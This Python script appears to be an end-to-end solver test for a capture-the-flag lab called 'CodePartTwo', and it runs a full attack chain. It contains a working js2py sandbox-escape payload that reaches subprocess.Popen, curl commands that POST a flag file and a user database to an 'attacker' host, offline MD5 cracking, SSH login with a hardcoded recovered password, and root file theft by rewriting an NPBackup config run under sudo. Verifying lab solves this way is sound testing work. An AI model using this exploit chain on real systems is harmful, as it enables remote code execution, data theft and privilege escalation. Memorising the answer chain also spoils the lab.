#!/usr/bin/env python3
"""Independent HTTP -> js2py -> SQLite -> SSH -> NPBackup player E2E."""
import http.server
import json
import hashlib
import os
import pathlib
import sqlite3
import tempfile
import threading
import time

import paramiko
import requests
import yaml

TARGET = os.environ.get("TARGET_URL", "http://codeparttwo:8000").rstrip("/")
WEB_FLAG = os.environ["CODEPARTTWO_WEB_FLAG"]
USER_FLAG = os.environ["CODEPARTTWO_USER_FLAG"]
ROOT_FLAG = os.environ["CODEPARTTWO_ROOT_FLAG"]
SSH_HOST = os.environ.get("SSH_HOST", "codeparttwo")
SSH_PORT = int(os.environ.get("SSH_PORT", "22"))
MARCO_PASSWORD = "sweetangelbabylove"
received = {}


class CallbackHandler(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length)
        received[self.path] = body
        self.send_response(204)
        self.end_headers()

    def log_message(self, *_args):
        pass


def require(condition, message):
    if not condition:
        raise AssertionError(message)


def wait_for_callback(path, timeout=15):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if path in received:
            return received[path]
        time.sleep(0.1)
    raise AssertionError("No callback received for " + path)


def run_js_command(command):
    command_literal = json.dumps(command)
    payload = """
let hacked = Object.getOwnPropertyNames({});
let bymarve = hacked.__getattribute__;
let n11 = bymarve("__getattribute__");
let obj = n11("__class__").__base__;
function findpopen(o) {
    let result;
    for (let i in o.__subclasses__()) {
        let item = o.__subclasses__()[i];
        if (item.__module__ == "subprocess" && item.__name__ == "Popen") return item;
        if (item.__name__ != "type" && (result = findpopen(item))) return result;
    }
}
findpopen(obj)(COMMAND, -1, null, -1, -1, -1, null, null, true).communicate();
"ok";
""".replace("COMMAND", command_literal)
    response = requests.post(TARGET + "/run_code", json={"code": payload}, timeout=20)
    require(response.status_code == 200, "js2py exploit request failed: " + str(response.status_code))
    require(response.json().get("result") == "ok", "js2py payload did not complete")


def main():
    server = http.server.ThreadingHTTPServer(("0.0.0.0", 9000), CallbackHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()

    try:
        # The vulnerable endpoint is intentionally unauthenticated in the source app.
        run_js_command("curl -fsS -X POST --data-binary @/home/app/app/instance/web.txt http://attacker:9000/web")
        web_value = wait_for_callback("/web").decode().strip()
        require(web_value == WEB_FLAG, "Web checkpoint did not match its immutable manifest")

        run_js_command("curl -fsS -X POST --data-binary @/home/app/app/instance/users.db http://attacker:9000/db")
        database_bytes = wait_for_callback("/db")
        with tempfile.TemporaryDirectory(prefix="codeparttwo-e2e-") as directory:
            db_path = pathlib.Path(directory) / "users.db"
            db_path.write_bytes(database_bytes)
            connection = sqlite3.connect(str(db_path))
            row = connection.execute(
                "SELECT password_hash FROM user WHERE username = ?", ("marco",)
            ).fetchone()
            connection.close()
            require(row is not None, "Marco account not found in the real SQLite database")
            candidates = [
                candidate.strip()
                for candidate in pathlib.Path("/tests/wordlist.txt").read_text().splitlines()
                if candidate.strip()
            ]
            recovered = [
                candidate
                for candidate in candidates
                if hashlib.md5(candidate.encode()).hexdigest() == row[0]
            ]
            require(
                MARCO_PASSWORD in recovered,
                "offline MD5 recovery failed for the SQLite verifier",
            )

        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(
            SSH_HOST,
            port=SSH_PORT,
            username="marco",
            password=MARCO_PASSWORD,
            allow_agent=False,
            look_for_keys=False,
            timeout=15,
        )
        try:
            stdin, stdout, stderr = ssh.exec_command("id -un && cat /home/marco/user.txt", timeout=20)
            output = stdout.read().decode().splitlines()
            error = stderr.read().decode()
            require(stdout.channel.recv_exit_status() == 0, "Marco SSH user stage failed: " + error)
            require(output and output[0] == "marco", "SSH did not establish the Marco identity")
            require(output[-1].strip() == USER_FLAG, "User Flag did not match its immutable manifest")

            stdin, stdout, stderr = ssh.exec_command("cat /root/root.txt", timeout=10)
            denied_status = stdout.channel.recv_exit_status()
            denied_error = stderr.read().decode()
            require(denied_status != 0 and "Permission denied" in denied_error, "Marco unexpectedly read the Root Flag directly")

            sftp = ssh.open_sftp()
            config_path = "/home/marco/npbackup.conf"
            config_file = sftp.open(config_path, "r")
            config = yaml.safe_load(config_file.read().decode())
            config_file.close()
            config["repos"]["default"]["backup_opts"]["paths"] = ["/root"]
            config["repos"]["default"]["backup_opts"]["source_type"] = "folder_list"
            config_file = sftp.open(config_path, "w")
            config_file.write(yaml.safe_dump(config, sort_keys=False))
            config_file.close()
            sftp.close()

            command = (
                "sudo -n /usr/local/bin/npbackup-cli "
                "-c /home/marco/npbackup.conf --repo-name default --backup --force"
            )
            stdin, stdout, stderr = ssh.exec_command(command, timeout=120)
            backup_out = stdout.read().decode()
            backup_err = stderr.read().decode()
            require(stdout.channel.recv_exit_status() == 0, "NPBackup real snapshot failed: " + backup_err[-1200:])

            dump_command = (
                "sudo -n /usr/local/bin/npbackup-cli "
                "-c /home/marco/npbackup.conf --repo-name default --dump /root/root.txt"
            )
            stdin, stdout, stderr = ssh.exec_command(dump_command, timeout=60)
            root_value = stdout.read().decode().strip()
            dump_err = stderr.read().decode()
            require(stdout.channel.recv_exit_status() == 0, "NPBackup --dump failed: " + dump_err[-1200:])
            require(root_value == ROOT_FLAG, "NPBackup dump did not return the immutable Root Flag")
        finally:
            ssh.close()

        print("CodePartTwo independent Web -> User -> Root player E2E passed")
    finally:
        server.shutdown()
        server.server_close()


if __name__ == "__main__":
    main()
